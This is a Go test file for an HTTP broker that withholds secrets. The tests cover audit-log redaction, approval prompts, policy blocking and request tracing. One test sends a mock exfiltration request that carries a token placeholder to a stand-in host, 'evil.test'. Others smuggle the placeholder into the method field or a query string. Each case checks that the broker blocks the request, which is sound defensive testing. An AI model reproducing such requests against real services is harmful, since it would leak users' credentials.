package broker

import (
	"context"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"
)

func TestRetainedEventsBounded(t *testing.T) {
	t.Parallel()
	var audits atomic.Int32
	b := startTestBroker(t, Options{
		Secrets: []Secret{{
			VarName:    "TOKEN",
			Value:      "bounded-events-secret-value",
			AllowHosts: []string{"localhost"},
		}},
		TempRoot: t.TempDir(),
		Audit: func(Event) {
			audits.Add(1)
		},
	})
	const total = maxRetainedEvents + 25
	for i := 0; i < total; i++ {
		b.recordEvent(Event{
			Action: "blocked_exfiltration",
			Host:   "127.0.0.1",
			Method: http.MethodGet,
			Path:   fmt.Sprintf("/event/%d", i),
		})
	}
	stats := b.Stats()
	if stats.Blocked != total {
		t.Fatalf("Blocked = %d, want %d", stats.Blocked, total)
	}
	if len(stats.Events) != maxRetainedEvents {
		t.Fatalf("len(Events) = %d, want %d", len(stats.Events), maxRetainedEvents)
	}
	if stats.Events[0].Path != "/event/25" || stats.Events[len(stats.Events)-1].Path != fmt.Sprintf("/event/%d", total-1) {
		t.Fatalf("retained events range: first=%q last=%q", stats.Events[0].Path, stats.Events[len(stats.Events)-1].Path)
	}
	if audits.Load() != total {
		t.Fatalf("audit callback calls = %d, want %d", audits.Load(), total)
	}
}

func TestMethodPlaceholderBlockedAndSanitizedInAuditLog(t *testing.T) {
	t.Parallel()
	const secretVal = "method-placeholder-secret-value-123456"
	logPath := filepath.Join(t.TempDir(), "method-audit.jsonl")
	audit, err := OpenAuditLog(logPath)
	if err != nil {
		t.Fatalf("OpenAuditLog: %v", err)
	}
	var hits atomic.Int32
	unapproved := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		hits.Add(1)
		w.WriteHeader(http.StatusOK)
	}))
	defer unapproved.Close()

	b, err := Start(Options{
		Secrets: []Secret{{
			VarName:    "TOKEN",
			Value:      secretVal,
			AllowHosts: []string{"localhost"},
		}},
		TempRoot: t.TempDir(),
		Audit:    audit.Record,
	})
	if err != nil {
		_ = audit.Close()
		t.Fatalf("Start: %v", err)
	}
	placeholder := b.Placeholders()["TOKEN"]
	method := "GET" + placeholder
	req, err := http.NewRequest(method, unapproved.URL+"/method", nil)
	if err != nil {
		_ = b.Close()
		_ = audit.Close()
		t.Fatal(err)
	}
	resp, err := newChildClient(t, b).Do(req)
	if err != nil {
		t.Fatalf("Do: %v", err)
	}
	body, err := io.ReadAll(resp.Body)
	_ = resp.Body.Close()
	if err != nil {
		t.Fatalf("read body: %v", err)
	}
	if resp.StatusCode != http.StatusForbidden || !strings.Contains(string(body), "withhold_broker_blocked") {
		t.Fatalf("status=%d body=%q, want blocked 403", resp.StatusCode, body)
	}
	if hits.Load() != 0 {
		t.Fatalf("unapproved upstream received %d requests, want 0", hits.Load())
	}

	b.recordEvent(Event{
		Action:  "blocked_policy",
		VarName: "TOKEN",
		Host:    "127.0.0.1",
		Method:  "X" + secretVal,
		Path:    "/method-secret",
	})
	if err := b.Close(); err != nil {
		t.Fatalf("Close: %v", err)
	}
	if err := audit.Close(); err != nil {
		t.Fatalf("audit Close: %v", err)
	}

	data, err := os.ReadFile(logPath)
	if err != nil {
		t.Fatalf("read audit log: %v", err)
	}
	text := string(data)
	if strings.Contains(text, placeholder) || strings.Contains(text, secretVal) {
		t.Fatalf("audit log leaked credential material: %s", text)
	}
	if !strings.Contains(text, redactedMarker) {
		t.Fatalf("audit log missing redacted method: %s", text)
	}
	lines := strings.Split(strings.TrimSuffix(text, "\n"), "\n")
	if len(lines) != 2 {
		t.Fatalf("audit log lines = %d, want 2: %q", len(lines), text)
	}
	var methods []string
	for _, line := range lines {
		var ev Event
		if err := json.Unmarshal([]byte(line), &ev); err != nil {
			t.Fatalf("decode event: %v", err)
		}
		methods = append(methods, ev.Method)
	}
	if methods[0] != "GET"+redactedMarker {
		t.Fatalf("blocked method audit = %q, want %q", methods[0], "GET"+redactedMarker)
	}
	if methods[1] != "X"+redactedMarker {
		t.Fatalf("secret method audit = %q, want %q", methods[1], "X"+redactedMarker)
	}
}

func TestOpenAuditLogPrivateAppendAndSymlink(t *testing.T) {
	t.Parallel()
	dir := t.TempDir()
	logPath := filepath.Join(dir, "audit.jsonl")
	if err := os.WriteFile(logPath, []byte("existing\n"), 0644); err != nil {
		t.Fatalf("seed audit log: %v", err)
	}
	audit, err := OpenAuditLog(logPath)
	if err != nil {
		t.Fatalf("OpenAuditLog: %v", err)
	}
	info, err := os.Stat(logPath)
	if err != nil {
		t.Fatalf("stat audit log: %v", err)
	}
	if runtime.GOOS != "windows" && info.Mode().Perm() != 0600 {
		t.Fatalf("audit log mode = %o, want 0600", info.Mode().Perm())
	}
	var wg sync.WaitGroup
	for i := 0; i < 16; i++ {
		wg.Add(1)
		go func(i int) {
			defer wg.Done()
			audit.Record(Event{
				Timestamp: time.Now().UTC().Format(time.RFC3339Nano),
				Action:    "injected",
				VarName:   "TOKEN",
				Host:      "example.com",
				Method:    http.MethodGet,
				Path:      fmt.Sprintf("/event/%d", i),
			})
		}(i)
	}
	wg.Wait()
	if err := audit.Close(); err != nil {
		t.Fatalf("Close: %v", err)
	}
	data, err := os.ReadFile(logPath)
	if err != nil {
		t.Fatalf("read audit log: %v", err)
	}
	lines := strings.Split(strings.TrimSuffix(string(data), "\n"), "\n")
	if len(lines) != 17 || lines[0] != "existing" {
		t.Fatalf("audit log lines = %d (first=%q), want 17", len(lines), lines[0])
	}
	seen := make(map[string]struct{}, 16)
	for _, line := range lines[1:] {
		var ev Event
		if err := json.Unmarshal([]byte(line), &ev); err != nil {
			t.Fatalf("invalid JSONL line %q: %v", line, err)
		}
		if ev.Action != "injected" || ev.VarName != "TOKEN" || ev.Host != "example.com" {
			t.Fatalf("unexpected event: %+v", ev)
		}
		if _, err := time.Parse(time.RFC3339Nano, ev.Timestamp); err != nil {
			t.Fatalf("invalid event timestamp %q: %v", ev.Timestamp, err)
		}
		seen[ev.Path] = struct{}{}
	}
	if len(seen) != 16 {
		t.Fatalf("recorded %d distinct paths, want 16", len(seen))
	}
	if runtime.GOOS != "windows" {
		target := filepath.Join(dir, "target.jsonl")
		if err := os.WriteFile(target, []byte("{}\n"), 0600); err != nil {
			t.Fatalf("write symlink target: %v", err)
		}
		link := filepath.Join(dir, "link.jsonl")
		if err := os.Symlink(target, link); err != nil {
			t.Fatalf("symlink: %v", err)
		}
		if _, err := OpenAuditLog(link); err == nil {
			t.Fatal("OpenAuditLog followed a symlink")
		}
	}
}

func TestBrokerAuditLogValueFreeJSONL(t *testing.T) {
	t.Parallel()
	const secretVal = "audit-secret-value-ABCDEFGHIJKLMNOPQRSTUVWXYZ012345"
	logPath := filepath.Join(t.TempDir(), "egress.jsonl")
	audit, err := OpenAuditLog(logPath)
	if err != nil {
		t.Fatalf("OpenAuditLog: %v", err)
	}
	allowed := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.WriteHeader(http.StatusOK)
		_, _ = io.WriteString(w, "ok")
	}))
	defer allowed.Close()
	b, err := Start(Options{
		Secrets: []Secret{{
			VarName:    "TOKEN",
			Value:      secretVal,
			AllowHosts: []string{"127.0.0.1"},
		}},
		TempRoot: t.TempDir(),
		Audit:    audit.Record,
	})
	if err != nil {
		t.Fatalf("Start: %v", err)
	}
	placeholder := b.Placeholders()["TOKEN"]
	client := newChildClient(t, b)
	req, err := http.NewRequest(http.MethodGet, allowed.URL+"/audit-ok", nil)
	if err != nil {
		t.Fatal(err)
	}
	req.Header.Set("Authorization", "Bearer "+placeholder)
	doOK(t, client, req)

	req, err = http.NewRequest(http.MethodGet, "http://example.com/audit-block?token="+url.QueryEscape(placeholder), nil)
	if err != nil {
		t.Fatal(err)
	}
	resp, err := client.Do(req)
	if err != nil {
		t.Fatalf("blocked Do: %v", err)
	}
	_ = resp.Body.Close()
	if resp.StatusCode != http.StatusForbidden {
		t.Fatalf("blocked status = %d, want 403", resp.StatusCode)
	}
	if err := b.Close(); err != nil {
		t.Fatalf("Close: %v", err)
	}
	if err := audit.Close(); err != nil {
		t.Fatalf("audit Close: %v", err)
	}
	info, err := os.Stat(logPath)
	if err != nil {
		t.Fatalf("stat audit log: %v", err)
	}
	if runtime.GOOS != "windows" && info.Mode().Perm() != 0600 {
		t.Fatalf("audit log mode = %o, want 0600", info.Mode().Perm())
	}
	data, err := os.ReadFile(logPath)
	if err != nil {
		t.Fatalf("read audit log: %v", err)
	}
	lines := strings.Split(strings.TrimSuffix(string(data), "\n"), "\n")
	if len(lines) != 2 {
		t.Fatalf("audit log lines = %d, want 2: %q", len(lines), data)
	}
	actions := make(map[string]bool, 2)
	for _, line := range lines {
		if strings.Contains(line, secretVal) || strings.Contains(line, placeholder) {
			t.Fatalf("audit log leaked credential material: %s", line)
		}
		var raw map[string]any
		if err := json.Unmarshal([]byte(line), &raw); err != nil {
			t.Fatalf("invalid JSONL line %q: %v", line, err)
		}
		for key := range raw {
			switch key {
			case "timestamp", "action", "var_name", "host", "method", "path":
			default:
				t.Fatalf("unexpected audit JSON key %q in line %s", key, line)
			}
		}
		var ev Event
		if err := json.Unmarshal([]byte(line), &ev); err != nil {
			t.Fatalf("decode event: %v", err)
		}
		if _, err := time.Parse(time.RFC3339Nano, ev.Timestamp); err != nil {
			t.Fatalf("invalid event timestamp %q: %v", ev.Timestamp, err)
		}
		actions[ev.Action] = true
	}
	if !actions["injected"] || !actions["blocked_exfiltration"] {
		t.Fatalf("audit actions = %v, want injected and blocked_exfiltration", actions)
	}
}

func TestAuditScrubsPlaceholdersAndSecretsInPath(t *testing.T) {
	t.Parallel()
	const secretVal = "withhold_synthetic_path_secret_987654"
	upstream := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.WriteHeader(http.StatusOK)
	}))
	defer upstream.Close()

	logPath := filepath.Join(t.TempDir(), "path-audit.jsonl")
	audit, err := OpenAuditLog(logPath)
	if err != nil {
		t.Fatalf("OpenAuditLog: %v", err)
	}
	b, err := Start(Options{
		Secrets: []Secret{{
			VarName:    "BOT_TOKEN",
			Value:      secretVal,
			AllowHosts: []string{"127.0.0.1"},
		}},
		Audit: audit.Record,
	})
	if err != nil {
		_ = audit.Close()
		t.Fatalf("Start: %v", err)
	}
	defer func() { _ = b.Close() }()

	placeholder := b.Placeholders()["BOT_TOKEN"]
	client := newChildClient(t, b)
	req, err := http.NewRequest(http.MethodGet, upstream.URL+"/bot"+placeholder+"/send", nil)
	if err != nil {
		t.Fatal(err)
	}
	resp, err := client.Do(req)
	if err != nil {
		t.Fatalf("Do: %v", err)
	}
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("status = %d, want 200", resp.StatusCode)
	}
	_ = resp.Body.Close()

	_ = b.Close()
	if err := audit.Close(); err != nil {
		t.Fatalf("audit Close: %v", err)
	}
	data, err := os.ReadFile(logPath)
	if err != nil {
		t.Fatalf("read audit log: %v", err)
	}
	text := string(data)
	if strings.Contains(text, secretVal) || strings.Contains(text, placeholder) {
		t.Fatalf("audit log leaked path credential material: %s", text)
	}
	if !strings.Contains(text, "[WITHHELD]") {
		t.Fatalf("expected scrubbed placeholder in path, got: %s", text)
	}
	if !strings.Contains(text, `"action":"injected"`) {
		t.Fatalf("missing injected audit action: %s", text)
	}
}

func TestInteractiveApproval(t *testing.T) {
	t.Parallel()
	newUpstream := func(t *testing.T) (*httptest.Server, *atomic.Int32) {
		t.Helper()
		var hits atomic.Int32
		srv := httptest.NewTLSServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			hits.Add(1)
			w.WriteHeader(http.StatusOK)
			_, _ = io.WriteString(w, "ok")
		}))
		t.Cleanup(srv.Close)
		return srv, &hits
	}
	const secretVal = "approval-secret-value-123456"

	doRequest := func(t *testing.T, client *http.Client, method, target, placeholder string) (*http.Response, []byte) {
		t.Helper()
		req, err := http.NewRequest(method, target, nil)
		if err != nil {
			t.Fatal(err)
		}
		req.Header.Set("Authorization", "Bearer "+placeholder)
		resp, err := client.Do(req)
		if err != nil {
			t.Fatalf("Do: %v", err)
		}
		body, err := io.ReadAll(resp.Body)
		_ = resp.Body.Close()
		if err != nil {
			t.Fatalf("read body: %v", err)
		}
		return resp, body
	}

	t.Run("allow once prompts each request", func(t *testing.T) {
		upstream, hits := newUpstream(t)
		var prompts atomic.Int32
		b := startTestBroker(t, Options{
			Secrets: []Secret{{
				VarName:    "API_KEY",
				Value:      secretVal,
				AllowHosts: []string{"127.0.0.1"},
				Approve:    true,
			}},
			TempRoot:          t.TempDir(),
			UpstreamTLSConfig: upstreamTLSConfig(t, upstream),
			ApproveFunc: func(ctx context.Context, req ApprovalRequest) (ApprovalDecision, error) {
				prompts.Add(1)
				return ApprovalAllowOnce, nil
			},
		})
		client := newChildClient(t, b)
		placeholder := b.Placeholders()["API_KEY"]
		for i := 0; i < 2; i++ {
			resp, _ := doRequest(t, client, http.MethodPost, upstream.URL+"/charge", placeholder)
			if resp.StatusCode != http.StatusOK {
				t.Fatalf("status = %d, want 200", resp.StatusCode)
			}
		}
		if prompts.Load() != 2 {
			t.Fatalf("prompts = %d, want 2", prompts.Load())
		}
		if hits.Load() != 2 {
			t.Fatalf("upstream hits = %d, want 2", hits.Load())
		}
		stats := b.Stats()
		if stats.Injected != 2 || stats.Blocked != 0 {
			t.Fatalf("unexpected stats: %+v", stats)
		}
	})

	t.Run("allow session caches per var host method", func(t *testing.T) {
		upstream, hits := newUpstream(t)
		var (
			mu       sync.Mutex
			requests []ApprovalRequest
		)
		b := startTestBroker(t, Options{
			Secrets: []Secret{{
				VarName:    "API_KEY",
				Value:      secretVal,
				AllowHosts: []string{"127.0.0.1"},
				Approve:    true,
			}},
			TempRoot:          t.TempDir(),
			UpstreamTLSConfig: upstreamTLSConfig(t, upstream),
			ApproveFunc: func(ctx context.Context, req ApprovalRequest) (ApprovalDecision, error) {
				mu.Lock()
				requests = append(requests, req)
				mu.Unlock()
				return ApprovalAllowSession, nil
			},
		})
		client := newChildClient(t, b)
		placeholder := b.Placeholders()["API_KEY"]
		for _, req := range []struct {
			method string
			path   string
		}{
			{http.MethodGet, "/first"},
			{http.MethodGet, "/second"},
			{http.MethodPost, "/third"},
		} {
			resp, _ := doRequest(t, client, req.method, upstream.URL+req.path, placeholder)
			if resp.StatusCode != http.StatusOK {
				t.Fatalf("%s %s status = %d, want 200", req.method, req.path, resp.StatusCode)
			}
		}
		mu.Lock()
		gotRequests := append([]ApprovalRequest(nil), requests...)
		mu.Unlock()
		if len(gotRequests) != 2 {
			t.Fatalf("prompts = %d, want 2", len(gotRequests))
		}
		if gotRequests[0].VarName != "API_KEY" || gotRequests[0].Host != "127.0.0.1" || gotRequests[0].Method != http.MethodGet || gotRequests[0].Path != "/first" {
			t.Fatalf("unexpected first approval request: %+v", gotRequests[0])
		}
		if gotRequests[1].Method != http.MethodPost || gotRequests[1].Path != "/third" {
			t.Fatalf("unexpected second approval request: %+v", gotRequests[1])
		}
		if hits.Load() != 3 {
			t.Fatalf("upstream hits = %d, want 3", hits.Load())
		}
		var allowed int
		for _, ev := range b.Stats().Events {
			if ev.Action == "approval_allowed" {
				allowed++
			}
		}
		if allowed != 3 {
			t.Fatalf("approval_allowed events = %d, want 3", allowed)
		}
	})

	t.Run("approve methods limits gating", func(t *testing.T) {
		upstream, hits := newUpstream(t)
		var prompts atomic.Int32
		b := startTestBroker(t, Options{
			Secrets: []Secret{{
				VarName:        "API_KEY",
				Value:          secretVal,
				AllowHosts:     []string{"127.0.0.1"},
				ApproveMethods: []string{"POST"},
			}},
			TempRoot:          t.TempDir(),
			UpstreamTLSConfig: upstreamTLSConfig(t, upstream),
			ApproveFunc: func(ctx context.Context, req ApprovalRequest) (ApprovalDecision, error) {
				prompts.Add(1)
				return ApprovalAllowOnce, nil
			},
		})
		client := newChildClient(t, b)
		placeholder := b.Placeholders()["API_KEY"]
		resp, _ := doRequest(t, client, http.MethodGet, upstream.URL+"/read", placeholder)
		if resp.StatusCode != http.StatusOK {
			t.Fatalf("GET status = %d, want 200", resp.StatusCode)
		}
		if prompts.Load() != 0 {
			t.Fatal("GET should not require approval when only POST is listed")
		}
		resp, _ = doRequest(t, client, http.MethodPost, upstream.URL+"/write", placeholder)
		if resp.StatusCode != http.StatusOK {
			t.Fatalf("POST status = %d, want 200", resp.StatusCode)
		}
		if prompts.Load() != 1 {
			t.Fatalf("POST prompts = %d, want 1", prompts.Load())
		}
		if hits.Load() != 2 {
			t.Fatalf("upstream hits = %d, want 2", hits.Load())
		}
	})

	t.Run("deny blocks without upstream dial", func(t *testing.T) {
		upstream, hits := newUpstream(t)
		var prompts atomic.Int32
		b := startTestBroker(t, Options{
			Secrets: []Secret{{
				VarName:    "API_KEY",
				Value:      secretVal,
				AllowHosts: []string{"127.0.0.1"},
				Approve:    true,
			}},
			TempRoot:          t.TempDir(),
			UpstreamTLSConfig: upstreamTLSConfig(t, upstream),
			ApproveFunc: func(ctx context.Context, req ApprovalRequest) (ApprovalDecision, error) {
				prompts.Add(1)
				return ApprovalDeny, nil
			},
		})
		client := newChildClient(t, b)
		placeholder := b.Placeholders()["API_KEY"]
		resp, body := doRequest(t, client, http.MethodPost, upstream.URL+"/denied", placeholder)
		if resp.StatusCode != http.StatusForbidden {
			t.Fatalf("status = %d, want 403", resp.StatusCode)
		}
		blocked := decodeForbiddenBody(t, body)
		if blocked.Error != "withhold_broker_approval_denied" || blocked.VarName != "API_KEY" || blocked.Host != "127.0.0.1" ||
			blocked.Method != http.MethodPost || blocked.Path != "/denied" {
			t.Fatalf("unexpected approval denial metadata: %+v", blocked)
		}
		if blocked.Hint == "" || !strings.Contains(blocked.Hint, "TTY") {
			t.Fatalf("unexpected approval denial hint: %q", blocked.Hint)
		}
		if strings.Contains(string(body), secretVal) || strings.Contains(string(body), placeholder) {
			t.Fatal("approval denial body leaked credential material")
		}
		if prompts.Load() != 1 {
			t.Fatalf("prompts = %d, want 1", prompts.Load())
		}
		if hits.Load() != 0 {
			t.Fatalf("upstream hits = %d, want 0", hits.Load())
		}
		stats := b.Stats()
		if stats.Blocked != 1 || stats.Injected != 0 {
			t.Fatalf("unexpected stats: injected=%d blocked=%d", stats.Injected, stats.Blocked)
		}
		var denied int
		for _, ev := range stats.Events {
			if ev.Action == "approval_denied" {
				denied++
			}
		}
		if denied != 1 {
			t.Fatalf("approval_denied events = %d, want 1", denied)
		}
	})

	t.Run("nil approve func fails closed", func(t *testing.T) {
		upstream, hits := newUpstream(t)
		b := startTestBroker(t, Options{
			Secrets: []Secret{{
				VarName:    "API_KEY",
				Value:      secretVal,
				AllowHosts: []string{"127.0.0.1"},
				Approve:    true,
			}},
			TempRoot:          t.TempDir(),
			UpstreamTLSConfig: upstreamTLSConfig(t, upstream),
		})
		client := newChildClient(t, b)
		resp, body := doRequest(t, client, http.MethodGet, upstream.URL+"/nil", b.Placeholders()["API_KEY"])
		if resp.StatusCode != http.StatusForbidden {
			t.Fatalf("status = %d, want 403", resp.StatusCode)
		}
		blocked := decodeForbiddenBody(t, body)
		if blocked.Error != "withhold_broker_approval_denied" {
			t.Fatalf("error = %q, want approval denied", blocked.Error)
		}
		if hits.Load() != 0 {
			t.Fatalf("upstream hits = %d, want 0", hits.Load())
		}
		if b.Stats().Blocked != 1 {
			t.Fatalf("Blocked = %d, want 1", b.Stats().Blocked)
		}
	})

	t.Run("timeout fails closed", func(t *testing.T) {
		upstream, hits := newUpstream(t)
		b := startTestBroker(t, Options{
			Secrets: []Secret{{
				VarName:    "API_KEY",
				Value:      secretVal,
				AllowHosts: []string{"127.0.0.1"},
				Approve:    true,
			}},
			TempRoot:          t.TempDir(),
			UpstreamTLSConfig: upstreamTLSConfig(t, upstream),
			ApprovalTimeout:   50 * time.Millisecond,
			ApproveFunc: func(ctx context.Context, req ApprovalRequest) (ApprovalDecision, error) {
				<-ctx.Done()
				return ApprovalDeny, ctx.Err()
			},
		})
		client := newChildClient(t, b)
		resp, body := doRequest(t, client, http.MethodGet, upstream.URL+"/timeout", b.Placeholders()["API_KEY"])
		if resp.StatusCode != http.StatusForbidden {
			t.Fatalf("status = %d, want 403", resp.StatusCode)
		}
		blocked := decodeForbiddenBody(t, body)
		if blocked.Error != "withhold_broker_approval_denied" {
			t.Fatalf("error = %q, want approval denied", blocked.Error)
		}
		if hits.Load() != 0 {
			t.Fatalf("upstream hits = %d, want 0", hits.Load())
		}
		if b.Stats().Blocked != 1 {
			t.Fatalf("Blocked = %d, want 1", b.Stats().Blocked)
		}
	})

	t.Run("close cancels hanging approval", func(t *testing.T) {
		upstream, hits := newUpstream(t)
		entered := make(chan struct{})
		var enteredOnce sync.Once
		b := startTestBroker(t, Options{
			Secrets: []Secret{{
				VarName:    "API_KEY",
				Value:      secretVal,
				AllowHosts: []string{"127.0.0.1"},
				Approve:    true,
			}},
			TempRoot:          t.TempDir(),
			UpstreamTLSConfig: upstreamTLSConfig(t, upstream),
			ApprovalTimeout:   5 * time.Second,
			ApproveFunc: func(ctx context.Context, req ApprovalRequest) (ApprovalDecision, error) {
				enteredOnce.Do(func() { close(entered) })
				<-ctx.Done()
				return ApprovalDeny, ctx.Err()
			},
		})
		client := newChildClient(t, b)
		placeholder := b.Placeholders()["API_KEY"]
		done := make(chan struct{})
		go func() {
			defer close(done)
			req, err := http.NewRequest(http.MethodGet, upstream.URL+"/hang", nil)
			if err != nil {
				return
			}
			req.Header.Set("Authorization", "Bearer "+placeholder)
			resp, err := client.Do(req)
			if err != nil {
				return
			}
			_, _ = io.Copy(io.Discard, resp.Body)
			_ = resp.Body.Close()
		}()
		select {
		case <-entered:
		case <-time.After(2 * time.Second):
			t.Fatal("approval callback was not entered")
		}
		closeDone := make(chan error, 1)
		go func() { closeDone <- b.Close() }()
		select {
		case err := <-closeDone:
			if err != nil {
				t.Fatalf("Close: %v", err)
			}
		case <-time.After(3 * time.Second):
			t.Fatal("Close did not cancel hanging approval promptly")
		}
		select {
		case <-done:
		case <-time.After(2 * time.Second):
			t.Fatal("request did not finish after Close")
		}
		if hits.Load() != 0 {
			t.Fatalf("upstream hits = %d, want 0", hits.Load())
		}
	})

	t.Run("concurrent requests serialize approval callbacks", func(t *testing.T) {
		upstream, hits := newUpstream(t)
		var (
			active    atomic.Int32
			maxActive atomic.Int32
			prompts   atomic.Int32
		)
		b := startTestBroker(t, Options{
			Secrets: []Secret{{
				VarName:    "API_KEY",
				Value:      secretVal,
				AllowHosts: []string{"127.0.0.1"},
				Approve:    true,
			}},
			TempRoot:          t.TempDir(),
			UpstreamTLSConfig: upstreamTLSConfig(t, upstream),
			ApproveFunc: func(ctx context.Context, req ApprovalRequest) (ApprovalDecision, error) {
				cur := active.Add(1)
				for {
					prev := maxActive.Load()
					if cur <= prev || maxActive.CompareAndSwap(prev, cur) {
						break
					}
				}
				prompts.Add(1)
				time.Sleep(15 * time.Millisecond)
				active.Add(-1)
				return ApprovalAllowOnce, nil
			},
		})
		client := newChildClient(t, b)
		placeholder := b.Placeholders()["API_KEY"]
		type result struct {
			status int
			err    error
		}
		results := make(chan result, 4)
		var wg sync.WaitGroup
		for i := 0; i < 4; i++ {
			wg.Add(1)
			go func(i int) {
				defer wg.Done()
				req, err := http.NewRequest(http.MethodPost, fmt.Sprintf("%s/concurrent/%d", upstream.URL, i), nil)
				if err != nil {
					results <- result{err: err}
					return
				}
				req.Header.Set("Authorization", "Bearer "+placeholder)
				resp, err := client.Do(req)
				if err != nil {
					results <- result{err: err}
					return
				}
				_, _ = io.ReadAll(resp.Body)
				_ = resp.Body.Close()
				results <- result{status: resp.StatusCode}
			}(i)
		}
		wg.Wait()
		close(results)
		for res := range results {
			if res.err != nil {
				t.Fatalf("concurrent request failed: %v", res.err)
			}
			if res.status != http.StatusOK {
				t.Fatalf("concurrent status = %d, want 200", res.status)
			}
		}
		if prompts.Load() != 4 {
			t.Fatalf("prompts = %d, want 4", prompts.Load())
		}
		if maxActive.Load() != 1 {
			t.Fatalf("max concurrent approval callbacks = %d, want 1", maxActive.Load())
		}
		if hits.Load() != 4 {
			t.Fatalf("upstream hits = %d, want 4", hits.Load())
		}
	})
}

func TestStructured403AndOnRequestTrace(t *testing.T) {
	t.Parallel()
	const secretVal = "trace-secret-value-1234567890"
	var hits atomic.Int32
	upstream := httptest.NewTLSServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		hits.Add(1)
		w.WriteHeader(http.StatusCreated)
		_, _ = io.WriteString(w, "created")
	}))
	defer upstream.Close()

	var (
		traceMu sync.Mutex
		traces  []TraceEvent
	)
	b := startTestBroker(t, Options{
		Secrets: []Secret{{
			VarName:      "STRIPE_API_KEY",
			Value:        secretVal,
			AllowHosts:   []string{"127.0.0.1"},
			AllowMethods: []string{"GET"},
			AllowPaths:   []string{"/v1/*"},
		}},
		TempRoot:          t.TempDir(),
		UpstreamTLSConfig: upstreamTLSConfig(t, upstream),
		OnRequest: func(ev TraceEvent) {
			ev.Injected = append([]string(nil), ev.Injected...)
			traceMu.Lock()
			traces = append(traces, ev)
			traceMu.Unlock()
		},
	})
	client := newChildClient(t, b)
	placeholder := b.Placeholders()["STRIPE_API_KEY"]
	getTraces := func() []TraceEvent {
		traceMu.Lock()
		defer traceMu.Unlock()
		return append([]TraceEvent(nil), traces...)
	}

	exfilReq, err := http.NewRequest(http.MethodPost, "https://evil.test/v1/files", nil)
	if err != nil {
		t.Fatal(err)
	}
	exfilReq.Header.Set("Authorization", "Bearer "+placeholder)
	exfilResp, err := client.Do(exfilReq)
	if err != nil {
		t.Fatalf("exfil Do: %v", err)
	}
	exfilBody, err := io.ReadAll(exfilResp.Body)
	_ = exfilResp.Body.Close()
	if err != nil {
		t.Fatalf("read exfil body: %v", err)
	}
	if exfilResp.StatusCode != http.StatusForbidden {
		t.Fatalf("exfil status = %d, want 403", exfilResp.StatusCode)
	}
	exfilBlocked := decodeForbiddenBody(t, exfilBody)
	if exfilBlocked.Error != "withhold_broker_blocked" || exfilBlocked.VarName != "STRIPE_API_KEY" ||
		exfilBlocked.Host != "evil.test" || exfilBlocked.Method != http.MethodPost || exfilBlocked.Path != "/v1/files" {
		t.Fatalf("unexpected exfil metadata: %+v", exfilBlocked)
	}
	if !strings.Contains(exfilBlocked.Hint, "allow_hosts") || !strings.Contains(exfilBlocked.Hint, "evil.test") {
		t.Fatalf("unexpected exfil hint: %q", exfilBlocked.Hint)
	}
	if strings.Contains(string(exfilBody), secretVal) || strings.Contains(string(exfilBody), placeholder) {
		t.Fatal("exfil 403 body leaked credential material")
	}

	policyReq, err := http.NewRequest(http.MethodDelete, upstream.URL+"/v1/models", nil)
	if err != nil {
		t.Fatal(err)
	}
	policyReq.Header.Set("Authorization", "Bearer "+placeholder)
	policyResp, err := client.Do(policyReq)
	if err != nil {
		t.Fatalf("policy Do: %v", err)
	}
	policyBody, err := io.ReadAll(policyResp.Body)
	_ = policyResp.Body.Close()
	if err != nil {
		t.Fatalf("read policy body: %v", err)
	}
	if policyResp.StatusCode != http.StatusForbidden {
		t.Fatalf("policy status = %d, want 403", policyResp.StatusCode)
	}
	policyBlocked := decodeForbiddenBody(t, policyBody)
	if policyBlocked.Error != "withhold_broker_policy_blocked" || policyBlocked.VarName != "STRIPE_API_KEY" ||
		policyBlocked.Host != "127.0.0.1" || policyBlocked.Method != http.MethodDelete || policyBlocked.Path != "/v1/models" {
		t.Fatalf("unexpected policy metadata: %+v", policyBlocked)
	}
	if !strings.Contains(policyBlocked.Hint, "allow_methods") || !strings.Contains(policyBlocked.Hint, "allow_paths") {
		t.Fatalf("unexpected policy hint: %q", policyBlocked.Hint)
	}
	if strings.Contains(string(policyBody), secretVal) || strings.Contains(string(policyBody), placeholder) {
		t.Fatal("policy 403 body leaked credential material")
	}
	if hits.Load() != 0 {
		t.Fatalf("policy-blocked request reached upstream %d times", hits.Load())
	}

	okReq, err := http.NewRequest(http.MethodGet, upstream.URL+"/v1/models", nil)
	if err != nil {
		t.Fatal(err)
	}
	okReq.Header.Set("Authorization", "Bearer "+placeholder)
	okResp, err := client.Do(okReq)
	if err != nil {
		t.Fatalf("ok Do: %v", err)
	}
	_, _ = io.ReadAll(okResp.Body)
	_ = okResp.Body.Close()
	if okResp.StatusCode != http.StatusCreated {
		t.Fatalf("ok status = %d, want 201", okResp.StatusCode)
	}
	if hits.Load() != 1 {
		t.Fatalf("upstream hits = %d, want 1", hits.Load())
	}

	gotTraces := getTraces()
	if len(gotTraces) != 3 {
		t.Fatalf("trace events = %d, want 3", len(gotTraces))
	}
	want := []TraceEvent{
		{Method: http.MethodPost, Host: "evil.test", Path: "/v1/files", Status: http.StatusForbidden, Blocked: "blocked_exfiltration", VarName: "STRIPE_API_KEY"},
		{Method: http.MethodDelete, Host: "127.0.0.1", Path: "/v1/models", Status: http.StatusForbidden, Blocked: "blocked_policy", VarName: "STRIPE_API_KEY"},
		{Method: http.MethodGet, Host: "127.0.0.1", Path: "/v1/models", Status: http.StatusCreated, Injected: []string{"STRIPE_API_KEY"}},
	}
	for i, ev := range gotTraces {
		if ev.Method != want[i].Method || ev.Host != want[i].Host || ev.Path != want[i].Path ||
			ev.Status != want[i].Status || ev.Blocked != want[i].Blocked || ev.VarName != want[i].VarName {
			t.Fatalf("trace event %d = %+v, want %+v", i, ev, want[i])
		}
		if len(ev.Injected) != len(want[i].Injected) {
			t.Fatalf("trace event %d injected = %v, want %v", i, ev.Injected, want[i].Injected)
		}
		for j := range ev.Injected {
			if ev.Injected[j] != want[i].Injected[j] {
				t.Fatalf("trace event %d injected = %v, want %v", i, ev.Injected, want[i].Injected)
			}
		}
